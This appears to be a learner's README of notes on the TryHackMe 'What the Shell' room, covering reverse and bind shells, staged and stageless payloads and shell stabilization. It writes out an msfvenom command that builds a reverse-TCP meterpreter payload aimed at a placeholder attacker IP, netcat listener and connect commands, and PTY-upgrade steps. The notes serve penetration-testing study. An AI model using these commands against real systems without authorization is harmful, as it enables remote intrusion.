# What-the-Shell-TryHackMe-Notes
🧠 Overview  This room focuses on how attackers gain command-line access to target systems using different types of shells. It also covers how to generate payloads and stabilize unstable shells during exploitation.  
Types of Shells
1. Reverse Shell

A reverse shell is when the target machine connects back to the attacker’s system.

Attacker → starts a listener
Target → initiates connection

✅ Useful when:

Target is behind a firewall
Inbound connections are blocked
2. Bind Shell

A bind shell is when the target machine opens a port and waits for the attacker to connect.

Target → opens a listening port
Attacker → connects to it

⚠️ Risk:

Easier to detect
May be blocked by firewalls
⚙️ Payload Generation (msfvenom)

Used to create custom payloads for exploitation.

Example:
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<attacker_ip> LPORT=<port> -f elf -o shell
Key Parameters:
-p → payload type
LHOST → attacker IP
LPORT → listening port
-f → output format (e.g., elf, exe)
-o → output file name
🎯 Staged vs Stageless Payloads
🔹 Staged Payload
Delivered in parts
Smaller initial payload
Example: meterpreter/reverse_tcp
🔹 Stageless Payload
Delivered in a single file
More stable but larger
Example: meterpreter_reverse_tcp
📡 Netcat Basics

Netcat is widely used for handling shells.

Listener:
nc -lvnp 4444
Connect:
nc <IP> <PORT>
🛠️ Shell Stabilization

Raw shells are often unstable and limited. Stabilization improves usability.

Python PTY Spawn:
python3 -c 'import pty; pty.spawn("/bin/bash")'
Fix Terminal:
export TERM=xterm
Background Shell:
CTRL + Z
stty raw -echo; fg
🔐 Upgrading Shell to Fully Interactive

Steps:

Spawn a proper TTY
Set environment variables
Adjust terminal settings

Result:

Arrow keys work
Tab completion enabled
Better command execution
⚠️ Common Issues
❌ Wrong IP (use VPN/tun0 IP)
❌ Port not listening
❌ Payload mismatch (staged vs stageless)
❌ File not executable (chmod +x)
❌ Firewall blocking connection
💡 Key Takeaways
Reverse shells are more practical in real-world scenarios
Payload selection matters depending on environment
Stabilizing shells is essential for effective post-exploitation
Understanding shell behavior improves exploitation success rate
🚀 Conclusion

This room builds a strong foundation in shell handling — a critical skill in penetration testing. Mastering these techniques allows smoother transitions from initial access to full system interaction.

🏷️ Tags

#CyberSecurity #EthicalHacking #TryHackMe #PenTesting #Linux #RedTeam
